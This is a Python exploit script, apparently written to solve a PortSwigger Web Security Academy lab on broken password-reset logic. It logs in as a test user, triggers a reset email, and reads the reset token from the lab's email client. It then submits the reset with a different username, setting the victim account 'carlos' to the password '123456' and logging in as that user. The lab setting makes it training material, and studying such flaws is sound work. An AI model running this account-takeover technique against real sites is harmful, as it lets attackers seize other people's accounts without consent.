# python authentication_solution_12.py -t https://0aa600d704587953812802cf00e900b1.web-security-academy.net/ -u wiener -p peter -vu carlos -ce https://exploit-0a0b00ec041c79b281db01f6017e0022.exploit-server.net/ --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time
import base64
import hashlib
import urllib.parse


class AuthenticationExploit:
    def __init__(self, target_url, username, password, victim_username, client_email, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.victim_username = victim_username
        self.client_email = client_email.rstrip('/')
        
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
    
    def login(self, username, password, follow_redirects=False):
        login_url = f"{self.url}/login"
        
        data = {
            "username": username,
            "password": password
        }
        
        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
    
        return res

    def logout(self, follow_redirects=False):
        logout_url = f"{self.url}/logout"

        res = self.session.get(logout_url, follow_redirects=follow_redirects)
        
        return res


    def my_account(self, follow_redirects=False):
        my_account_url = f"{self.url}/my-account"

        res = self.session.get(my_account_url, follow_redirects=follow_redirects)
        match = re.findall(r"(?<=id=\"user\-email\"\>).*(?=<\/span>)", res.text)

        return match[0]

    def forgot_password(self, username, follow_redirects=False):
        forgot_password_url = f"{self.url}/forgot-password"

        data = {
            "username": username
        }

        res = self.session.post(forgot_password_url, data=data, follow_redirects=follow_redirects)
        if "Please check your email for a reset password link." in res.text:
            return res

    def get_reset_password_url(self, follow_redirects=False):
        get_reset_password_url = f"{self.client_email}/email"

        res = self.session.get(get_reset_password_url, follow_redirects=follow_redirects)
        match = re.findall(r"(?<=target=\_blank\>).*(?=<\/a)", res.text)

        return match[0]

    
    def exploit(self):
        self.login(username=self.username, password=self.password)
        email = self.my_account()
        print(f"[-] DEBUG: {email}")

        self.logout()

        self.forgot_password(username=email)

        reset_password_url = self.get_reset_password_url()
        print(f"[-] DEBUG: {reset_password_url}")
        temp_forgot_password_token = reset_password_url.split("=")[1]
        print(f"[-] DEBUG: {temp_forgot_password_token}")

        data = {
            "temp-forgot-password-token": temp_forgot_password_token,
            "username": self.victim_username,
            "new-password-1": "123456",
            "new-password-2": "123456"
        }
        
        res = self.session.post(reset_password_url, data=data, follow_redirects=False)
        print(f"[-] DEBUG: {res.status_code}")
        if res.status_code == 302:
            print(f"[*] Successful change password {self.victim_username} to 123456")

        self.login(username=self.victim_username, password="123456", follow_redirects=False)
        res = self.login(username=self.victim_username, password="123456", follow_redirects=True)
        if "Congratulations, you solved the lab!" in res.text:
            print(f"[*] Solved lab!")

def main():
    parser = argparse.ArgumentParser(description="Lab: Password reset broken logic")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("-vu", "--victim-username", required=True, help="Victim username (carlos)")
    parser.add_argument("-ce", "--client-email", required=True, help="Client email URL (e.g. http://exploit-xxx.exploit-server.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = AuthenticationExploit(args.target, args.username, args.password, args.victim_username, args.client_email, args.proxy)
    exploit_bot.exploit()

if __name__ == "__main__":
    main()